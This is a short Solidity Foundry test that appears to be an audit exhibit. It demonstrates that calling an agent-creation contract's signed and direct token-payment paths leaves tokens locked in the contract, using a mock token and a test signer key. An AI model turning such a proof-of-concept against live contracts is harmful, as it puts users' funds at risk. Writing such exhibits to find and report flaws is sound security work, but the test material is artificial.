// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_444_L06_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        mockToken.mint(signer, 1000e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), 1000e18);

        _attacker(signer);

        string memory proposal = "proposal-data";
        string memory url = "https://example.com";

        // WithSig path
        bytes32 pid1 = keccak256("test-project-1");
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid1, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(signer);
        blueprint.createAgentWithTokenWithSig(pid1, proposal, address(0), url, address(mockToken), sig);

        // Direct path for comparison
        bytes32 pid2 = keccak256("test-project-2");
        vm.prank(signer);
        blueprint.createAgentWithToken(pid2, proposal, address(0), url, address(mockToken));

        // Claimed harmful outcome: funds locked in the blueprint contract
        uint256 contractBal = mockToken.balanceOf(address(blueprint));
        assertGt(contractBal, 0, "no funds locked in contract");
    }
}
